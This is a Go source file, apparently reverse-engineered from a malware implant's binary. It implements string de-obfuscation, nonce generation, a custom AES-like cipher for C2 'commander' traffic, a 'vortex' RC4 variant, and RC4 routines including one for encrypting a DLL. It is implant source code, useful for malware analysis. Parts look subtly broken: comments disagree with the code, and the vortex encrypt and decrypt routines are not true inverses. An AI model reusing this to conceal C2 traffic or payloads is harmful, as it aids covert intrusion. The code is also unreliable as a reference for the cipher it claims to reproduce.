// brute_crypter.go - random material, string obfuscation and the custom
// block cipher used for C2 / commander traffic.
//
// Recovered from: main.GenNonce (0x715380), main.GenRandomBytes (0x715660),
// main.ifsc (0x715880), main.KeyExpansionCore/KeyExpansion (0x7159e0/0x715ba0),
// main.ShiftRowsLeft/Right, main.MixColumns/MixInverseColumns,
// main.encryptmsg/decryptmsg, main.EncryptVortexMsg/DecryptVortexMsg.
package main

import (
	"crypto/rand"
	"crypto/rc4"
	"encoding/base64"
	"math/big"
	"strings"
)

var base64Std = base64.StdEncoding

// GenNonce returns a random upper-case base32 string of at least 32 chars.
// Original: draws rand.Int(2^130-1), renders it in base 32 and upper-cases it,
// appending a second draw if the first one is shorter than 32 characters.
func GenNonce() string {
	// 160 bits -> exactly 32 base32 characters (matches the observed tokens).
	max := new(big.Int).Exp(big.NewInt(2), big.NewInt(160), nil)
	max.Sub(max, big.NewInt(1))

	draw := func() string {
		n, err := rand.Int(rand.Reader, max)
		if err != nil {
			osExit(1)
			return "<nil>"
		}
		return strings.ToUpper(n.Text(32))
	}

	s := draw()
	if len(s) >= 32 {
		return s
	}
	return s + draw()
}

// GenRandomBytes returns n random characters from randomCharset.
func GenRandomBytes(n int) string {
	out := make([]rune, n)
	for i := range out {
		v, err := randIntn(len(randomCharset))
		if err != nil {
			v = 0
		}
		out[i] = rune(randomCharset[v])
	}
	return string(out)
}

// ifsc de-obfuscates the hard-coded strings of the binary: every third byte
// carries an alternating +/- offset (1,1,2,2,3,3 ...).
func ifsc(data []byte) string {
	out := make([]byte, len(data))
	for i := range data {
		b := data[i]
		switch {
		case i < 3:
			out[i] = b - 1
		case i < 6:
			out[i] = b + 1
		case i < 9:
			out[i] = b - 2
		case i < 12:
			out[i] = b + 2
		case i < 15:
			out[i] = b - 3
		case i < 18:
			out[i] = b + 3
		case i < 21:
			out[i] = b - 4
		case i < 24:
			out[i] = b + 4
		case i < 27:
			out[i] = b - 5
		case i < 30:
			out[i] = b + 5
		case i < 33:
			out[i] = b - 6
		default:
			out[i] = b + 6
		}
	}
	return string(out)
}

// ---------------------------------------------------------------------------
// AES-like block cipher (16 byte blocks, 176 byte schedule)
// ---------------------------------------------------------------------------

// KeyExpansionCore performs RotWord / SubWord / Rcon on a 4 byte word.
func KeyExpansionCore(word []byte, sched []byte, round int) {
	tmp := make([]byte, 4)
	copy(tmp, word)

	word[0] = tmp[1]
	word[1] = tmp[2]
	word[2] = tmp[3]
	word[3] = tmp[0]

	word[0] = aesSbox[word[0]]
	word[1] = aesSbox[word[1]]
	word[2] = aesSbox[word[2]]
	word[3] = aesSbox[word[3]]

	word[0] ^= aesRcon[round]
}

// KeyExpansion expands a 16 byte key into the 176 byte round-key schedule.
func KeyExpansion(key []byte, sched []byte) {
	for i := 0; i < 16; i++ {
		sched[i] = key[i]
	}
	var t [4]byte
	round := 1
	for i := 16; i < 176; i += 4 {
		for j := 0; j < 4; j++ {
			t[j] = sched[i-4+j]
		}
		if i%16 == 0 {
			KeyExpansionCore(t[:], sched, round)
			round++
		}
		for j := 0; j < 4; j++ {
			sched[i+j] = t[j] ^ sched[i-16+j]
		}
	}
}

// ShiftRowsLeft shifts the rows of a column-major 4x4 state to the left.
func ShiftRowsLeft(s []byte) {
	var t [16]byte
	t[0] = s[0]
	t[1] = s[5]
	t[2] = s[10]
	t[3] = s[15]
	t[4] = s[4]
	t[5] = s[9]
	t[6] = s[14]
	t[7] = s[3]
	t[8] = s[8]
	t[9] = s[13]
	t[10] = s[2]
	t[11] = s[7]
	t[12] = s[12]
	t[13] = s[1]
	t[14] = s[6]
	t[15] = s[11]
	copy(s, t[:])
}

// ShiftRowsRight shifts the rows of a column-major 4x4 state to the right.
func ShiftRowsRight(s []byte) {
	var t [16]byte
	t[0] = s[0]
	t[1] = s[13]
	t[2] = s[10]
	t[3] = s[7]
	t[4] = s[4]
	t[5] = s[1]
	t[6] = s[14]
	t[7] = s[11]
	t[8] = s[8]
	t[9] = s[5]
	t[10] = s[2]
	t[11] = s[15]
	t[12] = s[12]
	t[13] = s[9]
	t[14] = s[6]
	t[15] = s[3]
	copy(s, t[:])
}

func xtime(b byte) byte { return (b << 1) ^ (0x1b & byte((int8(b) >> 7))) }

// MixColumns applies the AES mix-columns step on every 16 byte block of s.
func MixColumns(s []byte) {
	for off := 0; off+16 <= len(s); off += 16 {
		s := s[off : off+16]
		var t [16]byte
		for c := 0; c < 4; c++ {
			a0, a1, a2, a3 := s[c*4+0], s[c*4+1], s[c*4+2], s[c*4+3]
			t[c*4+0] = xtime(a0) ^ (xtime(a1) ^ a1) ^ a2 ^ a3
			t[c*4+1] = a0 ^ xtime(a1) ^ (xtime(a2) ^ a2) ^ a3
			t[c*4+2] = a0 ^ a1 ^ xtime(a2) ^ (xtime(a3) ^ a3)
			t[c*4+3] = (xtime(a0) ^ a0) ^ a1 ^ a2 ^ xtime(a3)
		}
		copy(s, t[:])
	}
}

// mul returns a*b in GF(2^8).
func mul(a, b byte) byte {
	var p byte
	for b > 0 {
		if b&1 != 0 {
			p ^= a
		}
		a = xtime(a)
		b >>= 1
	}
	return p
}

// MixInverseColumns is the inverse of MixColumns.
func MixInverseColumns(s []byte) {
	for off := 0; off+16 <= len(s); off += 16 {
		s := s[off : off+16]
		var t [16]byte
		for c := 0; c < 4; c++ {
			a0, a1, a2, a3 := s[c*4+0], s[c*4+1], s[c*4+2], s[c*4+3]
			t[c*4+0] = mul(a0, 0x0e) ^ mul(a1, 0x0b) ^ mul(a2, 0x0d) ^ mul(a3, 0x09)
			t[c*4+1] = mul(a0, 0x09) ^ mul(a1, 0x0e) ^ mul(a2, 0x0b) ^ mul(a3, 0x0d)
			t[c*4+2] = mul(a0, 0x0d) ^ mul(a1, 0x09) ^ mul(a2, 0x0e) ^ mul(a3, 0x0b)
			t[c*4+3] = mul(a0, 0x0b) ^ mul(a1, 0x0d) ^ mul(a2, 0x09) ^ mul(a3, 0x0e)
		}
		copy(s, t[:])
	}
}

// encryptmsg encrypts a 16 byte block in place.
// Signature mirrors the original: dst is modified, key is the 16 byte key
// (unused directly) and sched the expanded schedule.
func encryptmsg(dst []byte, key []byte, sched []byte) {
	var st [16]byte
	copy(st[:], dst[:16])

	// AddRoundKey with round key 0.
	for i := 0; i < 16; i++ {
		st[i] ^= sched[i]
	}

	MixInverseColumns(st[:])

	for round := 0; round < 9; round++ {
		for i := 0; i < 16; i++ {
			st[i] = aesSbox[st[i]]
		}
		ShiftRowsLeft(st[:])
		MixColumns(st[:])
		ShiftRowsRight(st[:])
		for i := 0; i < 16; i++ {
			st[i] ^= sched[16*(round+1)+i]
		}
		ShiftRowsLeft(st[:])
	}

	for i := 0; i < 16; i++ {
		st[i] = aesSbox[st[i]]
	}
	ShiftRowsLeft(st[:])
	for i := 0; i < 16; i++ {
		st[i] ^= sched[160+i]
	}
	copy(dst, st[:])
}

// decryptmsg is the inverse of encryptmsg.
func decryptmsg(dst []byte, key []byte, sched []byte) {
	var st [16]byte
	copy(st[:], dst[:16])

	for i := 0; i < 16; i++ {
		st[i] ^= sched[160+i]
	}
	ShiftRowsRight(st[:])
	for i := 0; i < 16; i++ {
		st[i] = aesInvSbox[st[i]]
	}

	for round := 8; round >= 0; round-- {
		ShiftRowsRight(st[:])
		for i := 0; i < 16; i++ {
			st[i] ^= sched[16*(round+1)+i]
		}
		ShiftRowsLeft(st[:])
		MixInverseColumns(st[:])
		ShiftRowsRight(st[:])
		for i := 0; i < 16; i++ {
			st[i] = aesInvSbox[st[i]]
		}
	}

	MixColumns(st[:])
	for i := 0; i < 16; i++ {
		st[i] ^= sched[i]
	}
	copy(dst, st[:])
}

// EncryptVortexMsg is the second (RC4 flavoured) block cipher variant used by
// the "vortex" message encoding.
func EncryptVortexMsg(dst []byte, key []byte, sched []byte) {
	var st [16]byte
	copy(st[:], dst[:16])

	ks := rc4Bytes(st[:], 16)
	for i := 0; i < 16; i++ {
		ks[i] ^= key[i]
	}

	for round := 0; round < 9; round++ {
		for i := 0; i < 16; i++ {
			ks[i] = aesSbox[ks[i]]
		}
		ShiftRowsLeft(ks)
		MixColumns(ks)
		for i := 0; i < 16; i++ {
			ks[i] ^= sched[16*(round+1)+i]
		}
	}

	for i := 0; i < 16; i++ {
		ks[i] = aesSbox[ks[i]]
	}
	ShiftRowsLeft(ks)
	for i := 0; i < 16; i++ {
		ks[i] ^= sched[160+i]
	}
	copy(dst, ks)
}

// DecryptVortexMsg is the inverse of EncryptVortexMsg.
func DecryptVortexMsg(dst []byte, key []byte, sched []byte) {
	var st [16]byte
	copy(st[:], dst[:16])

	for i := 0; i < 16; i++ {
		st[i] ^= sched[160+i]
	}
	ShiftRowsRight(st[:])
	for i := 0; i < 16; i++ {
		st[i] = aesInvSbox[st[i]]
	}

	for round := 8; round >= 0; round-- {
		for i := 0; i < 16; i++ {
			st[i] ^= sched[16*(round+1)+i]
		}
		MixInverseColumns(st[:])
		ShiftRowsRight(st[:])
		for i := 0; i < 16; i++ {
			st[i] = aesInvSbox[st[i]]
		}
	}

	for i := 0; i < 16; i++ {
		st[i] ^= key[i]
	}
	// Final RC4 step: XOR the state with RC4 keystream keyed by the state.
	ks := rc4Bytes(st[:], 16)
	copy(dst, ks)
}

// rc4Bytes returns n bytes of RC4 keystream for the given key.
func rc4Bytes(key []byte, n int) []byte {
	out := make([]byte, n)
	c, err := rc4.NewCipher(key)
	if err != nil {
		return out
	}
	c.XORKeyStream(out, out)
	return out
}

// rc4EncryptEncodeToString RC4-encrypts data with key and optionally base64
// encodes the result.
func rc4EncryptEncodeToString(key []byte, data []byte, encode bool) string {
	out := make([]byte, len(data))
	if c, err := rc4.NewCipher(key); err == nil {
		c.XORKeyStream(out, data)
	}
	if encode {
		return base64Std.EncodeToString(out)
	}
	return string(out)
}

// rc4EncryptDllToBytes RC4-encrypts data and returns raw bytes.
func rc4EncryptDllToBytes(key []byte, data []byte) []byte {
	out := make([]byte, len(data))
	if c, err := rc4.NewCipher(key); err == nil {
		c.XORKeyStream(out, data)
	}
	return out
}
